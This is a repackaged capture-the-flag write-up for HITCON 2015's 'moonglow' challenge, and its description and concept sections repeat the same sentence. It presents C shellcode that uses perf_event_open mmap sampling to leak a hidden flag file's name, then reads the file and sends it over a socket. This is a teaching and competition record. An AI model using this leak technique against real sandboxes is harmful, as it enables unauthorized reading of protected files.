# moonglow (misc 300)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-06A89CF72DE3FEBD`
> Repository: pwning/public-writeup
> Original path: hitcon2015/misc300-moonglow/writeup.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2015/misc300-moonglow/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hitcon 2015
**Difficulty:** 

## Description

We got fairly close, but did not complete this in time before the game was over :/ Here we present a working solution for this challenge that we worked on *after* the competition ended.

## Concept

We got fairly close, but did not complete this in time before the game was over :/ Here we present a working solution for this challenge that we worked on *after* the competition ended.

## Objective

Reproduce the documented solution for moonglow (misc 300) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

netcat

## Phases

### exploitation: Solution

Note that we use our custom shellcode compiler environment which is not shipped with this write-up. But the important part here is that perf_event_open syscall can be used to initiate the performance monitoring -- more importantly, you can set bits for sampling mmap data. Then, you can read the randomly generated filename (that contains the flag) in PERF_RECORD_MMAP record, which then can be opened and read to get the flag.

```c
void Main(void) {

  ...

  struct perf_event_attr pe;
  struct perf_event_mmap_page mp;

  memset(&pe, 0, sizeof(struct perf_event_attr));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(struct perf_event_attr);
  pe.config = PERF_COUNT_SW_DUMMY;
  pe.disabled = 0;
  pe.exclude_kernel = 1;
  pe.exclude_hv = 1;
  pe.mmap = 1;
  pe.mmap_data = 1;

  char buf[1024];
  memset(buf, 'A', 80);
  buf[80] = '\n';

  int fd = Syscall(__NR_perf_event_open, &pe, 3, -1, -1, 0);
  char* rbuf = Syscall(__NR_mmap, NULL, 0x1000 + 0x4000, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  Syscall(__NR_write, 1, buf, 81);

  struct timespec ts;
  ts.tv_sec = 1;
  ts.tv_nsec = 0;
  Syscall(__NR_nanosleep, &ts, &ts);

  fd = Syscall(__NR_open, rbuf+0x1028, 0, 0);
  Syscall(__NR_read, fd, buf, 100);

  SendLen(sockfd, buf, 100, 0);
  SendLen(sockfd, "\n", 1, 0);

fail:
  Syscall(__NR_exit_group, 0);
}
```

## Source

- Repository: `pwning/public-writeup`
- Path: `hitcon2015/misc300-moonglow/writeup.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2015/misc300-moonglow/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
